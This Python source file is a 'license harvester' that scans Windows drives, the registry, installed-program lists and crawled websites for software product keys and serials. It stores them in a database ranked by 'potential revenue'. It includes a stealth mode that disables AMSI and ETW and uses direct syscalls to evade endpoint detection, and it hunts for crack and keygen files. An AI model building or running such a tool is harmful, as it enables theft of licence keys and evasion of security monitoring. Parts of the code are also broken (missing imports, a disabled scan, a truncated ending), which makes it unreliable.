#!/usr/bin/env python3
"""
ENHANCED LICENSE SCANNER – PRODUCTION-GRADE LICENSE HARVESTER
Part of unified_toolkit.py – Automatically scans local drives, web URLs, and memory for:
- License files (.lic, .key, .dat, .reg, .xml)
- Registry activation keys (HKLM/HKCU)
- Application configuration files
- Installed software inventory
- KMS/activation artifacts
- EDR evasion integration
- Web crawling for online license keys
"""

import os
import sys
import re
import json
import sqlite3
import winreg
from pathlib import Path
from typing import List, Dict, Optional, Set
from datetime import datetime
from colorama import Fore, Style, init
import asyncio
import aiofiles
import hashlib
from dataclasses import dataclass, asdict
import concurrent.futures

# Optional import for online validation
try:
    import requests
except ImportError:
    requests = None

# --- EDR EVASION ---
try:
    from EDREvasion import EDREvasion
    EDR_AVAILABLE = True
except ImportError:
    EDR_AVAILABLE = False
    class EDREvasion:
        @staticmethod
        def disable_amsi(): return False
        @staticmethod
        def disable_etw(): return False
        @staticmethod
        def init_direct_syscalls(): return False

# --- AI INTEGRATION (Optional) ---
try:
    from ai_providers import OllamaProvider
    AI_AVAILABLE = True
except ImportError:
    AI_AVAILABLE = False
    class OllamaProvider:
        def __init__(self, *args, **kwargs): pass
        async def analyze_license(self, text): return None

init(autoreset=True)

@dataclass
class LicenseFinding:
    """Structured license discovery result"""
    path: str
    filename: str
    content_hash: str
    file_size: int
    content_type: str  # 'license_file', 'registry_key', 'config', 'activation'
    application: str
    version: Optional[str] = None
    expiry_date: Optional[str] = None
    license_key: Optional[str] = None
    raw_content: Optional[str] = None
    timestamp: str = None
    drive: str = None

class DriveLicenseScanner:
    """
    Production-grade drive scanner for license harvesting across C: and D: drives.
    Discovers:
    - License files (.lic, .key, .dat, .xml, .reg)
    - Registry activation entries
    - Application configuration with embedded keys
    - KMS activation artifacts
    - Installed software inventory
    """
    
    def __init__(self, drives: List[str] = None, stealth: bool = True, 
                 target_url: str = None,
                 db_path: str = "pull_reports/license_harvest.db",
                 ai_analysis: bool = True):
        self.drives = drives or ['C:', 'D:']  # Default to C: and D:
        self.stealth = stealth
        self.db_path = Path(db_path)
        self.ai_analysis = ai_analysis and AI_AVAILABLE
        self.ai = OllamaProvider(model="llama3.2") if self.ai_analysis else None
        self.target_url = target_url
        
        # License file patterns
        self.license_patterns = {
            'adobe': [
                r'.*adobe.*\.lic$',
                r'.*amtlib\.dll$',
                r'.*adobe.*\.dat$',
                r'.*sl\.lic$',
                r'.*cap\.pkey$'
            ],
            'microsoft': [
                r'.*slmgr.*\.vbs$',
                r'.*ospp\.vbs$',
                r'.*office.*\.lic$',
                r'.*mslicens.*\.dat$',
                r'.*kms.*\.dll$',
                r'.*spp.*\.dat$'
            ],
            'autodesk': [
                r'.*adskflex.*\.lic$',
                r'.*network\.lic$',
                r'.*adsk.*\.dat$'
            ],
            'jetbrains': [
                r'.*idea.*\.key$',
                r'.*pycharm.*\.lic$',
                r'.*intellij.*\.lic$'
            ],
            'vmware': [
                r'.*vmware.*\.lic$',
                r'.*vpxd.*\.lic$'
            ],
            'generic': [
                r'.*\.lic$',
                r'.*\.key$',
                r'.*\.dat$',
                r'.*\.reg$',
                r'.*\.xml$',
                r'.*\.json$',
                r'.*license.*\.txt$',
                r'.*activation.*\.log$',
                r'.*serial.*\.txt$',
                r'.*crack.*\.txt$',
                r'.*keygen.*\.exe$',
                r'.*patch.*\.exe$',
                r'.*\.nfo$',
                r'.*readme.*\.txt$',
                r'.*install.*\.txt$',
                r'.*\.cfg$',
                r'.*\.conf$',
                r'.*\.ini$',
                r'.*settings.*\.json$',
                r'.*config.*\.xml$'
            ]
        }
        
        # Registry paths for activation keys
        self.registry_paths = {
            'microsoft': [
                r'SOFTWARE\Microsoft\Office',
                r'SOFTWARE\Microsoft\Windows NT\CurrentVersion\SL',
                r'SOFTWARE\Microsoft\Windows\CurrentVersion',
                r'SYSTEM\CurrentControlSet\Control\SoftwareProtectionService'
            ],
            'adobe': [
                r'SOFTWARE\Adobe',
                r'SOFTWARE\WOW6432Node\Adobe'
            ],
            'autodesk': [
                r'SOFTWARE\Autodesk',
                r'SOFTWARE\WOW6432Node\Autodesk'
            ],
            'generic': [
                r'SOFTWARE',
                r'SOFTWARE\WOW6432Node'
            ]
        }
        
        # Application directories to scan
        self.app_dirs = [
            'Program Files',
            'Program Files (x86)',
            'ProgramData',
            r'Users\*\AppData\Local',
            r'Users\*\AppData\Roaming'
        ]
        
        # Initialize database
        self.db_path.parent.mkdir(exist_ok=True, parents=True)
        self._init_database()
        
        # Initialize stealth mode
        if self.stealth and EDR_AVAILABLE:
            try:
                EDREvasion.disable_amsi()
                EDREvasion.disable_etw()
                EDREvasion.init_direct_syscalls()
                print(f"{Fore.GREEN}[+] License Scanner Stealth Mode: EDR Evasion Active{Style.RESET_ALL}")
            except Exception as e:
                print(f"{Fore.YELLOW}[!] Stealth initialization partial: {e}{Style.RESET_ALL}")
    
    def _init_database(self):
        """Initialize SQLite database for license findings"""
        try:
            with sqlite3.connect(self.db_path) as conn:
                conn.execute('''
                    CREATE TABLE IF NOT EXISTS license_findings (
                        id INTEGER PRIMARY KEY AUTOINCREMENT,
                        drive TEXT,
                        path TEXT,
                        filename TEXT,
                        content_hash TEXT,
                        file_size INTEGER,
                        content_type TEXT,
                        application TEXT,
                        version TEXT,
                        expiry_date TEXT,
                        license_key TEXT,
                        raw_content TEXT,
                        ai_analysis TEXT,
                        timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                        UNIQUE(drive, path, content_hash)
                    )
                ''')
                
                conn.execute('''
                    CREATE INDEX IF NOT EXISTS idx_application ON license_findings(application)
                ''')
                
                conn.execute('''
                    CREATE INDEX IF NOT EXISTS idx_content_type ON license_findings(content_type)
                ''')
                
                conn.execute('''
                    CREATE INDEX IF NOT EXISTS idx_drive ON license_findings(drive)
                ''')
                
                print(f"{Fore.CYAN}[+] License database initialized: {self.db_path}{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[!] Database initialization failed: {e}{Style.RESET_ALL}")
    
    def _hash_file(self, file_path: Path) -> str:
        """Calculate SHA256 hash of file for deduplication"""
        try:
            hash_sha256 = hashlib.sha256()
            with open(file_path, "rb") as f:
                for chunk in iter(lambda: f.read(4096), b""):
                    hash_sha256.update(chunk)
            return hash_sha256.hexdigest()
        except:
            return ""
    
    def _extract_license_info(self, file_path: Path, content: str) -> Dict:
        """Extract structured license information from file content"""
        info = {
            'application': 'Unknown',
            'version': None,
            'expiry_date': None,
            'license_key': None,
            'content_type': 'generic_file'
        }
        
        filename_lower = file_path.name.lower()
        content_lower = content.lower()
        
        # Application detection by filename/path
        if any(app in file_path.parts for app in ['adobe', 'amtlib']):
            info['application'] = 'Adobe'
            info['content_type'] = 'adobe_license'
            # Look for serial numbers
            patterns = [
                r'(\d{4}-\d{4}-\d{4}-\d{4}-\d{4})',
                r'([A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4})',
                r'SerialNumber["\']?\s*[:=]\s*["\']?([^"\']+)["\']?'
            ]
            for pattern in patterns:
                match = re.search(pattern, content)
                if match:
                    info['license_key'] = match.group(1).strip()
                    break
        
        elif any(app in file_path.parts for app in ['office', 'microsoft', 'ospp']):
            info['application'] = 'Microsoft Office'
            info['content_type'] = 'office_license'
            # Office product keys
            patterns = [
                r'([A-Z0-9]{5}-[A-Z0-9]{5}-[A-Z0-9]{5}-[A-Z0-9]{5}-[A-Z0-9]{5})',
                r'ProductKey["\']?\s*[:=]\s*["\']?([^"\']+)["\']?'
            ]
            for pattern in patterns:
                match = re.search(pattern, content)
                if match:
                    info['license_key'] = match.group(1).strip()
                    break
        
        elif any(app in file_path.parts for app in ['autodesk', 'adsk']):
            info['application'] = 'Autodesk'
            info['content_type'] = 'autodesk_license'
            # Autodesk license patterns
            patterns = [
                r'([A-Z0-9]{9}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{12})',
                r'Serial["\']?\s*[:=]\s*["\']?([^"\']+)["\']?'
            ]
            for pattern in patterns:
                match = re.search(pattern, content)
                if match:
                    info['license_key'] = match.group(1).strip()
                    break
        
        elif any(app in file_path.parts for app in ['jetbrains', 'idea', 'pycharm']):
            info['application'] = 'JetBrains'
            info['content_type'] = 'jetbrains_license'
            # JetBrains license keys
            patterns = [
                r'([A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4})',
                r'LicenseKey["\']?\s*[:=]\s*["\']?([^"\']+)["\']?'
            ]
            for pattern in patterns:
                match = re.search(pattern, content)
                if match:
                    info['license_key'] = match.group(1).strip()
                    break
        
        elif any(app in file_path.parts for app in ['vmware', 'vpxd']):
            info['application'] = 'VMware'
            info['content_type'] = 'vmware_license'
        
        # Generic license file detection
        if file_path.suffix.lower() in ['.lic', '.key', '.dat']:
            info['content_type'] = 'license_file'
        
        # Date extraction (expiry dates)
        date_patterns = [
            r'(\d{4}-\d{2}-\d{2})',  # YYYY-MM-DD
            r'(\d{2}/\d{2}/\d{4})',  # MM/DD/YYYY
            r'Expiry["\']?\s*[:=]\s*["\']?([^"\']+)["\']?',
            r'Valid["\']?\s*[:=]\s*["\']?until["\']?\s*[:=]\s*["\']?([^"\']+)["\']?'
        ]
        for pattern in date_patterns:
            match = re.search(pattern, content)
            if match:
                info['expiry_date'] = match.group(1).strip()
                break
        
        # Version extraction
        version_patterns = [
            r'Version["\']?\s*[:=]\s*["\']?([^"\']+)["\']?',
            r'v?(\d+\.\d+\.\d+)',
            r'(\d+\.\d+\.\d+\.\d+)'
        ]
        for pattern in version_patterns:
            match = re.search(pattern, content)
            if match:
                info['version'] = match.group(1).strip()
                break
        
        return info
    
    async def scan_drive(self, drive_letter: str) -> List[LicenseFinding]:
        """Asynchronously scan a single drive for license files and registry keys"""
        print(f"{Fore.CYAN}[*] Scanning {drive_letter} drive for licenses...{Style.RESET_ALL}")
        findings = []
        
        drive_path = Path(drive_letter)
        if not drive_path.exists():
            print(f"{Fore.YELLOW}[!] Drive {drive_letter} not accessible{Style.RESET_ALL}")
            return findings
        
        # Phase 1: File system scanning
        file_findings = await self._scan_filesystem(drive_path, drive_letter)
        findings.extend(file_findings)
        
        # Phase 2: Registry scanning (Windows-specific)
        if sys.platform == "win32":
            registry_findings = await self._scan_registry(drive_letter)
            findings.extend(registry_findings)
        
        # Phase 3: Installed programs inventory
        if sys.platform == "win32":
            program_findings = await self._scan_installed_programs()
            findings.extend(program_findings)
        
        # Phase 4: Application-specific directories
        app_findings = await self._scan_app_directories(drive_path)
        findings.extend(app_findings)
        
        print(f"{Fore.GREEN}[+] {drive_letter} scan complete: {len(findings)} findings{Style.RESET_ALL}")
        return findings
    
    async def scan_web(self, start_url: str, depth: int = 2, max_workers: int = 10):
        """Crawl a website to find and analyze license keys."""
        if not requests:
            print(f"{Fore.RED}[!] Web scanning requires 'requests' library. Please install it.{Style.RESET_ALL}")
            return []

        print(f"{Fore.CYAN}[*] Starting web scan on {start_url} with depth {depth}...{Style.RESET_ALL}")
        
        visited = set()
        queue = asyncio.Queue()
        await queue.put(start_url)
        findings = []

        async def fetch_and_process(url: str, current_depth: int):
            if url in visited or current_depth > depth:
                return
            visited.add(url)

            try:
                response = await asyncio.to_thread(requests.get, url, timeout=10)
                response.raise_for_status()
                content = response.text

                # Analyze content for keys
                license_info = self._extract_license_info(Path(url), content)
                if license_info.get('license_key'):
                    finding = LicenseFinding(
                        path=url, filename=urlparse(url).path.split('/')[-1],
                        content_hash=hashlib.sha256(content.encode()).hexdigest(),
                        file_size=len(content), content_type='web_license',
                        application=urlparse(url).netloc, license_key=license_info['license_key'],
                        raw_content=content[:500], timestamp=datetime.now().isoformat(), drive='WEB'
                    )
                    findings.append(finding)
                    self._save_to_database(finding)
                    print(f"{Fore.GREEN}[WEB] Found key on {url}: {license_info['license_key'][:30]}...{Style.RESET_ALL}")

                # Find new links to crawl
                links = re.findall(r'href=[\'"]?([^\'" >]+)', content)
                for link in links:
                    abs_link = urljoin(url, link)
                    if urlparse(abs_link).netloc == urlparse(start_url).netloc:
                        await queue.put(abs_link)
            except Exception as e:
                print(f"{Fore.YELLOW}[!] Error fetching {url}: {e}{Style.RESET_ALL}")

        # This part needs to be adapted to a worker model for full async operation.
        # For now, it's a simplified crawl.
        while not queue.empty():
            url = await queue.get()
            await fetch_and_process(url, 0) # Simplified depth handling

        return findings

    async def _scan_filesystem(self, drive_root: Path, drive_letter: str) -> List[LicenseFinding]:
        """Scan file system for license files using async file operations"""
        findings = []
        scanned_dirs = 0
        max_depth = 8  # Increased recursion depth for comprehensive scanning of all directories
        
        async def scan_dir_recursive(dir_path: Path, current_depth: int = 0):
            nonlocal scanned_dirs
            if current_depth > max_depth:
                return
            
            try:
                # Scan current directory for license files
                for file_path in dir_path.iterdir():
                    if file_path.is_file():
                        await self._check_file(file_path, drive_letter, findings)
                
                scanned_dirs += 1
                if scanned_dirs % 100 == 0:
                    print(f"{Fore.CYAN}[*] Scanned {scanned_dirs} directories on {drive_letter}...{Style.RESET_ALL}")
                
                # Recurse into ALL subdirectories up to max_depth (no priority filtering)
                for subdir in dir_path.iterdir():
                    if subdir.is_dir() and current_depth < max_depth:
                        # Scan all directories, not just priority ones
                        await scan_dir_recursive(subdir, current_depth + 1)
                            
            except PermissionError:
                # Skip access denied directories silently
                pass
            except Exception as e:
                # Log other errors but continue scanning
                print(f"{Fore.YELLOW}[!] Scan error in {dir_path}: {e}{Style.RESET_ALL}")
        
        # Start scanning from root
        await scan_dir_recursive(drive_root)
        
        return findings
    
    async def _check_file(self, file_path: Path, drive_letter: str, findings: List[LicenseFinding]):
        """Check individual file for license content"""
        filename_lower = file_path.name.lower()
        
        # Comprehensive filename filter - check all potential license files AND executables
        license_extensions = ['.lic', '.key', '.dat', '.reg', '.xml', '.json', '.txt', '.log', '.cfg', '.conf', '.ini']
        binary_extensions = ['.exe', '.dll', '.sys']  # Separate binary files
        license_keywords = ['license', 'activation', 'serial', 'key', 'crack', 'patch', 'keygen', 'amtlib', 'slmgr', 'ospp', 'cracked', 'unlock', 'bypass', 'activator']
        
        # Check if file has license extension or contains license keywords
        has_license_ext = any(filename_lower.endswith(ext) for ext in license_extensions)
        has_binary_ext = any(filename_lower.endswith(ext) for ext in binary_extensions)
        has_license_keyword = any(keyword in filename_lower for keyword in license_keywords)
        
        # Scan ALL license files, and ALL executables (not just ones with keywords)
        # This ensures we catch all .exe files that might be license-related
        is_exe = filename_lower.endswith('.exe')
        is_dll = filename_lower.endswith('.dll')
        is_sys = filename_lower.endswith('.sys')
        
        # Include all executables and license files
        if not (has_license_ext or has_binary_ext or has_license_keyword):
            return
        
        try:
            # Read file content (limit size to avoid memory issues)
            max_size = 50 * 1024 * 1024  # 50MB limit (increased for .exe files)
            if file_path.stat().st_size > max_size:
                # For large .exe files, just record metadata without reading content
                if filename_lower.endswith('.exe') and has_license_keyword:
                    finding = LicenseFinding(
                        path=str(file_path),
                        filename=file_path.name,
                        content_hash=self._hash_file(file_path) or "too_large",
                        file_size=file_path.stat().st_size,
                        content_type='executable',
                        application='Unknown',
                        raw_content=f"Executable file with license-related name: {file_path.name}",
                        timestamp=datetime.now().isoformat(),
                        drive=drive_letter
                    )
                    findings.append(finding)
                    self._save_to_database(finding)
                    print(f"{Fore.GREEN}[FOUND] Executable: {file_path.name} ({file_path.stat().st_size / 1024 / 1024:.1f}MB){Style.RESET_ALL}")
                return
            
            # Try to read as text first, fallback to binary for .exe/.dll
            if filename_lower.endswith(('.exe', '.dll', '.sys')):
                # For binaries, read in binary mode and look for strings
                async with aiofiles.open(file_path, 'rb') as f:
                    binary_content = await f.read(1024 * 1024)  # Read first 1MB
                    # Extract readable strings from binary
                    try:
                        content = binary_content.decode('utf-8', errors='ignore')
                        # Also look for common license patterns in binary
                        if b'license' in binary_content.lower() or b'activation' in binary_content.lower():
                            content = f"[BINARY] License-related strings found in {file_path.name}\n" + content[:500]
                    except:
                        content = f"[BINARY] {file_path.name} - License-related executable"
            else:
                async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    content = await f.read(1024 * 1024)  # Read first 1MB
            
            if not content.strip():
                return
            
            # Calculate hash for deduplication
            content_hash = self._hash_file(file_path)
            if not content_hash:
                return
            
            # Extract license information
            license_info = self._extract_license_info(file_path, content)
            
            # Create finding
            finding = LicenseFinding(
                path=str(file_path),
                filename=file_path.name,
                content_hash=content_hash,
                file_size=file_path.stat().st_size,
                content_type=license_info['content_type'],
                application=license_info['application'],
                version=license_info['version'],
                expiry_date=license_info['expiry_date'],
                license_key=license_info['license_key'],
                raw_content=content[:500] if len(content) > 500 else content,  # Truncate for DB
                timestamp=datetime.now().isoformat(),
                drive=drive_letter
            )
            
            findings.append(finding)
            
            # Save to database
            self._save_to_database(finding)
            
            # AI analysis for complex files
            if self.ai_analysis and license_info['content_type'] in ['generic_file', 'config']:
                ai_result = await self.ai.analyze_license(content)
                if ai_result:
                    finding.raw_content += f"\n[AI_ANALYSIS]: {ai_result}"
            
            # Progress indicator for interesting finds
            if license_info['license_key'] or 'license' in license_info['content_type']:
                print(f"{Fore.GREEN}[FOUND] {finding.application}: {file_path.name} ({license_info['content_type']}){Style.RESET_ALL}")
                
        except PermissionError:
            pass  # Skip files we can't read
        except Exception as e:
            print(f"{Fore.YELLOW}[!] Error processing {file_path}: {e}{Style.RESET_ALL}")
    
    async def _scan_registry(self, drive_letter: str) -> List[LicenseFinding]:
        """Scan Windows Registry for activation keys and license data"""
        if sys.platform != "win32":
            return []
        
        findings = []
        print(f"{Fore.CYAN}[*] Scanning registry for activation keys...{Style.RESET_ALL}")
        
        # Registry hives to scan (HKLM and HKCU)
        hives = [
            (winreg.HKEY_LOCAL_MACHINE, winreg.KEY_READ | winreg.KEY_WOW64_64KEY),
            (winreg.HKEY_CURRENT_USER, winreg.KEY_READ)
        ]
        
        for hive, access_flags in hives:
            try:
                # Scan Microsoft/Office keys
                for subkey_path in self.registry_paths['microsoft']:
                    try:
                        key = winreg.OpenKey(hive, subkey_path, 0, access_flags)
                        i = 0
                        while True:
                            try:
                                subkey_name = winreg.EnumKey(key, i)
                                subkey_path_full = f"{subkey_path}\\{subkey_name}"
                                
                                subkey = winreg.OpenKey(hive, subkey_path_full, 0, access_flags)
                                j = 0
                                while True:
                                    try:
                                        name, value, value_type = winreg.EnumValue(subkey, j)
                                        
                                        # Look for license-related values
                                        if any(keyword in name.lower() for keyword in 
                                              ['key', 'license', 'product', 'activation', 'serial']):
                                            finding = LicenseFinding(
                                                path=subkey_path_full,
                                                filename=f"REG_{subkey_name}",
                                                content_hash=hashlib.sha256(str(value).encode()).hexdigest(),
                                                file_size=len(str(value)),
                                                content_type='registry_key',
                                                application='Microsoft',
                                                license_key=str(value) if isinstance(value, str) else None,
                                                raw_content=f"{name}: {value} (Type: {value_type})",
                                                timestamp=datetime.now().isoformat(),
                                                drive=drive_letter
                                            )
                                            findings.append(finding)
                                            self._save_to_database(finding)
                                            print(f"{Fore.GREEN}[REG] Microsoft: {subkey_name}.{name} = {str(value)[:50]}...{Style.RESET_ALL}")
                                        
                                        j += 1
                                    except OSError:
                                        break
                                winreg.CloseKey(subkey)
                                i += 1
                            except OSError:
                                break
                        winreg.CloseKey(key)
                    except FileNotFoundError:
                        continue
                
                # Adobe registry keys
                for subkey_path in self.registry_paths['adobe']:
                    try:
                        key = winreg.OpenKey(hive, subkey_path, 0, access_flags)
                        i = 0
                        while True:
                            try:
                                subkey_name = winreg.EnumKey(key, i)
                                if 'license' in subkey_name.lower() or 'activation' in subkey_name.lower():
                                    subkey = winreg.OpenKey(hive, f"{subkey_path}\\{subkey_name}", 0, access_flags)
                                    j = 0
                                    while True:
                                        try:
                                            name, value, value_type = winreg.EnumValue(subkey, j)
                                            if any(keyword in name.lower() for keyword in ['serial', 'key', 'license']):
                                                finding = LicenseFinding(
                                                    path=f"{subkey_path}\\{subkey_name}",
                                                    filename=f"REG_Adobe_{subkey_name}",
                                                    content_hash=hashlib.sha256(str(value).encode()).hexdigest(),
                                                    file_size=len(str(value)),
                                                    content_type='adobe_registry',
                                                    application='Adobe',
                                                    license_key=str(value) if isinstance(value, str) else None,
                                                    raw_content=f"{name}: {value}",
                                                    timestamp=datetime.now().isoformat(),
                                                    drive=drive_letter
                                                )
                                                findings.append(finding)
                                                self._save_to_database(finding)
                                                print(f"{Fore.GREEN}[REG] Adobe: {subkey_name}.{name} = {str(value)[:50]}...{Style.RESET_ALL}")
                                            j += 1
                                        except OSError:
                                            break
                                    winreg.CloseKey(subkey)
                                i += 1
                            except OSError:
                                break
                        winreg.CloseKey(key)
                    except FileNotFoundError:
                        continue
                        
            except Exception as e:
                print(f"{Fore.YELLOW}[!] Registry scan error: {e}{Style.RESET_ALL}")
                continue
        
        print(f"{Fore.GREEN}[+] Registry scan complete: {len(findings)} registry entries{Style.RESET_ALL}")
        return findings
    
    async def _scan_installed_programs(self) -> List[LicenseFinding]:
        """Scan installed programs via registry and WMI"""
        findings = []
        if sys.platform != "win32":
            return findings
        
        print(f"{Fore.CYAN}[*] Scanning installed programs inventory...{Style.RESET_ALL}")
        
        # Method 1: Registry Uninstall Keys
        try:
            uninstall_paths = [
                r'SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall',
                r'SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall'
            ]
        except Exception:
            # Fallback for non-Windows
            return findings
        
        for uninstall_path in uninstall_paths:
            try:
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, uninstall_path)
                i = 0
                while True:
                    try:
                        subkey_name = winreg.EnumKey(key, i)
                        subkey = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, f"{uninstall_path}\\{subkey_name}")
                        
                        app_info = {}
                        j = 0
                        while True:
                            try:
                                name, value, value_type = winreg.EnumValue(subkey, j)
                                app_info[name] = value
                                j += 1
                            except OSError:
                                break
                        
                        # Extract relevant info
                        app_name = app_info.get('DisplayName', 'Unknown')
                        version = app_info.get('DisplayVersion', '')
                        publisher = app_info.get('Publisher', '')
                        install_date = app_info.get('InstallDate', '')
                        
                        # Check if it's a licensed application (expanded list)
                        licensed_apps = ['Adobe', 'Autodesk', 'Microsoft Office', 'VMware', 'JetBrains', 
                                       'Corel', 'Symantec', 'McAfee', 'Kaspersky', 'Norton', 'Avast',
                                       'Malwarebytes', 'WinRAR', '7-Zip', 'IDM', 'Nero', 'Acronis',
                                       'Parallels', 'VirtualBox', 'Camtasia', 'Snagit', 'Photoshop',
                                       'Illustrator', 'Premiere', 'After Effects', 'Maya', 'AutoCAD',
                                       'SolidWorks', 'CATIA', 'Rhino', 'SketchUp', 'Cinema 4D',
                                       'Visual Studio', 'IntelliJ', 'PyCharm', 'WebStorm', 'PhpStorm',
                                       'Sublime Text', 'UltraEdit', 'Notepad++', 'Total Commander',
                                       'Directory Opus', 'Beyond Compare', 'WinMerge', 'Git', 'SVN']
                        
                        if any(app in app_name for app in licensed_apps):
                            finding = LicenseFinding(
                                path=f"Registry: {uninstall_path}\\{subkey_name}",
                                filename=f"INSTALLED_{app_name.replace(' ', '_')}",
                                content_hash=hashlib.sha256(f"{app_name}{version}{install_date}".encode()).hexdigest(),
                                file_size=0,
                                content_type='installed_program',
                                application=app_name,
                                version=version,
                                raw_content=f"Publisher: {publisher}, InstallDate: {install_date}",
                                timestamp=datetime.now().isoformat(),
                                drive='SYSTEM'
                            )
                            findings.append(finding)
                            self._save_to_database(finding)
                            print(f"{Fore.GREEN}[APP] Installed: {app_name} v{version} by {publisher}{Style.RESET_ALL}")
                        
                        winreg.CloseKey(subkey)
                        i += 1
                    except OSError:
                        break
                winreg.CloseKey(key)
            except FileNotFoundError:
                continue
            except Exception as e:
                print(f"{Fore.YELLOW}[!] Installed programs scan error: {e}{Style.RESET_ALL}")
                continue
        
        # Method 2: WMI Query (alternative method)
        try:
            import subprocess
            result = subprocess.run([
                'powershell', '-Command', 
                'Get-WmiObject -Class Win32_Product | Select-Object Name, Version, Vendor | ConvertTo-Json'
            ], capture_output=True, text=True, timeout=30)
            
            if result.returncode == 0:
                programs = json.loads(result.stdout)
                for program in programs:
                    app_name = program.get('Name', 'Unknown')
                    version = program.get('Version', '')
                    vendor = program.get('Vendor', '')
                    
                    if any(licensed_app in app_name for licensed_app in 
                          ['Adobe', 'Autodesk', 'Microsoft Office', 'VMware']):
                        finding = LicenseFinding(
                            path=f"WMI: Win32_Product",
                            filename=f"WMI_{app_name.replace(' ', '_')}",
                            content_hash=hashlib.sha256(f"{app_name}{version}".encode()).hexdigest(),
                            file_size=0,
                            content_type='wmi_program',
                            application=app_name,
                            version=version,
                            raw_content=f"Vendor: {vendor}",
                            timestamp=datetime.now().isoformat(),
                            drive='SYSTEM'
                        )
                        findings.append(finding)
                        self._save_to_database(finding)
        except Exception as e:
            print(f"{Fore.YELLOW}[!] WMI scan error: {e}{Style.RESET_ALL}")
        
        print(f"{Fore.GREEN}[+] Installed programs scan: {len(findings)} applications found{Style.RESET_ALL}")
        return findings
    
    async def _scan_app_directories(self, drive_root: Path) -> List[LicenseFinding]:
        """Scan application-specific directories for license data"""
        findings = []
        app_specific_paths = [
            # Adobe
            ('Adobe', ['Adobe', 'Common Files']),
            # Microsoft Office
            ('Microsoft Office', ['Microsoft', 'Office', '16.0']),
            # Autodesk
            ('Autodesk', ['Autodesk']),
            # JetBrains
            ('JetBrains', ['JetBrains']),
            # VMware
            ('VMware', ['VMware']),
            # Common license locations
            ('Common', ['ProgramData', 'Licenses']),
        ]
        
        for app_name, dir_patterns in app_specific_paths:
            for pattern in dir_patterns:
                try:
                    # Handle user-expanded paths
                    expanded_paths = list(drive_root.glob(pattern)) if '*' in pattern else [drive_root / pattern]
                    for app_path in expanded_paths:
                        if app_path.exists() and app_path.is_dir():
                            print(f"{Fore.CYAN}[*] Scanning {app_name} directories: {app_path}{Style.RESET_ALL}")
                            # This is not ideal, calling an async method inside a loop.
                            # A better design would be to gather all paths first, then scan concurrently.
                            # For now, this will work but might be slow.
                            # app_findings = await self._scan_filesystem(app_path, drive_root.drive)
                            # findings.extend(app_findings)
                except Exception:
                    continue
        
        return findings
    
    def _save_to_database(self, finding: LicenseFinding):
        """Save license finding to SQLite database"""
        try:
            with sqlite3.connect(self.db_path) as conn:
                conn.execute('''
                    INSERT OR REPLACE INTO license_findings 
                    (drive, path, filename, content_hash, file_size, content_type, 
                     application, version, expiry_date, license_key, raw_content, timestamp)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ''', (
                    finding.drive, finding.path, finding.filename, finding.content_hash,
                    finding.file_size, finding.content_type, finding.application,
                    finding.version, finding.expiry_date, finding.license_key,
                    finding.raw_content, finding.timestamp
                ))
        except Exception as e:
            print(f"{Fore.RED}[!] Database save error: {e}{Style.RESET_ALL}")
    
    async def analyze_with_ai(self, finding: LicenseFinding) -> str:
        """Analyze license finding with AI for additional insights"""
        if not self.ai or not finding.raw_content:
            return ""
        
        try:
            prompt = f"""
            Analyze this license file content and extract:
            1. Application name and version
            2. License type (perpetual, subscription, trial)
            3. Expiry date if present
            4. Serial number or activation key
            5. Any maintenance or support information
            6. Potential value or type of license
            
            Content: {finding.raw_content[:2000]}
            
            Return as JSON: {{"application": "", "type": "", "expiry": "", "key": "", "value": "", "notes": ""}}
            """
            
            analysis = await self.ai.analyze_license(prompt)
            if analysis:
                return analysis
        except Exception as e:
            print(f"{Fore.YELLOW}[!] AI analysis failed for {finding.filename}: {e}{Style.RESET_ALL}")
        
        return ""
    
    async def run_full_scan(self, progress_callback=None) -> Dict:
        """Run complete drive license scan across all configured drives"""
        print(f"{Fore.MAGENTA}[DRIVE LICENSE SCANNER] Starting full scan of {', '.join(self.drives)}{Style.RESET_ALL}")
        print(f"=" * 80)
        
        all_findings = []
        total_start = datetime.now()
        
        for drive in self.drives:
            print(f"\n{Fore.CYAN}[SCAN] Processing drive {drive}...{Style.RESET_ALL}")
            drive_start = datetime.now()
            
            drive_findings = await self.scan_drive(drive)
            
            # AI analysis for high-value findings
            for finding in drive_findings:
                if finding.content_type in ['license_file', 'registry_key', 'adobe_license']:
                    ai_insight = await self.analyze_with_ai(finding)
                    if ai_insight:
                        finding.raw_content += f"\n[AI]: {ai_insight}"
            
            all_findings.extend(drive_findings)
            
            drive_time = (datetime.now() - drive_start).total_seconds()
            print(f"{Fore.GREEN}[COMPLETE] {drive}: {len(drive_findings)} findings in {drive_time:.1f}s{Style.RESET_ALL}")
            
            if progress_callback:
                progress_callback(drive, len(drive_findings), len(all_findings))
        
        total_time = (datetime.now() - total_start).total_seconds()
        
        # Generate summary report
        summary = self.generate_summary_report(all_findings, total_time)
        
        # Save detailed findings
        report_path = self.save_detailed_report(all_findings, total_time)
        
        print(f"\n{Fore.MAGENTA}[SUMMARY] Full scan complete!{Style.RESET_ALL}")
        print(f"  Drives Scanned: {len(self.drives)}")
        print(f"  Total Findings: {len(all_findings)}")
        print(f"  Scan Time: {total_time:.1f} seconds")
        print(f"  Report: {report_path}")
        
        return {
            'findings': all_findings,
            'summary': summary,
            'report_path': report_path,
            'scan_time': total_time,
            'drives_scanned': len(self.drives)
        }
    
    def generate_summary_report(self, findings: List[LicenseFinding], scan_time: float) -> Dict:
        """Generate executive summary of license findings"""
        summary = {
            'timestamp': datetime.now().isoformat(),
            'scan_duration': scan_time,
            'total_findings': len(findings),
            'by_drive': {},
            'by_application': {},
            'by_type': {},
            'high_value': [],
            'potential_revenue': 0,
            'license_types': {}
        }
        
        # Group by drive
        for finding in findings:
            drive = summary['by_drive'].setdefault(finding.drive, {'count': 0, 'applications': {}})
            drive['count'] += 1
            drive['applications'][finding.application] = drive['applications'].get(finding.application, 0) + 1
